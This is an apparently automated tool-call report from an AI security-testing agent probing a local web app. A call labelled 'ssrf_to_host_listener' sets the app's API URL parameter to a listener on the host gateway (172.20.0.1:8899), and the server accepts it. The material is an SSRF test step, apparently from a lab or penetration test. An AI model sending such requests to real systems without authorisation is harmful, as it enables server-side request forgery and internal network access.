# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mu9OTrRAtT5DjRcmc6R6qZjDB5
- **Identifier**: ssrf_to_host_listener

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: false
https: auto
max-body-size: 4096
max-requests: 100
method: GET
query:
    url: http://172.20.0.1:8899/selftest
redirect-times: 3
runtime_id: 4c3e1ace-7da4-45fd-95a8-1afbc4908128
timeout: 10
url: http://127.0.0.1:32887/api/set
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 47,
  "duration_ms": 5,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 200,
  "transport_error": null
}

OBSERVATIONS:
[info] request: GET http://127.0.0.1:32887/api/set
[info] request packet (223 bytes):
GET /api/set?url=http%3A%2F%2F172.20.0.1%3A8899%2Fselftest HTTP/1.1
Host: 127.0.0.1:32887
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] response: HTTP/1.1 200 OK (body size: 47)
[info] response packet (195 bytes):
HTTP/1.1 200 OK
Server: nginx/1.31.1
Date: Wed, 02 Dec 2026 05:32:33 GMT
Content-Type: text/plain
Connection: keep-alive
Content-Length: 47

API URL set to: http://172.20.0.1:8899/selftest


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/101_do_http_request_ssrf_to_host_listener/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/101_do_http_request_ssrf_to_host_listener/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/101_do_http_request_ssrf_to_host_listener/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/101_do_http_request_ssrf_to_host_listener/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/101_do_http_request_ssrf_to_host_listener/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/101_do_http_request_ssrf_to_host_listener/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/99_session_20261202_4c3e1/task_react-http12700132887the_developer_w-3Mu7LTkW/tool_calls/101_do_http_request_ssrf_to_host_listener/manifest.json)
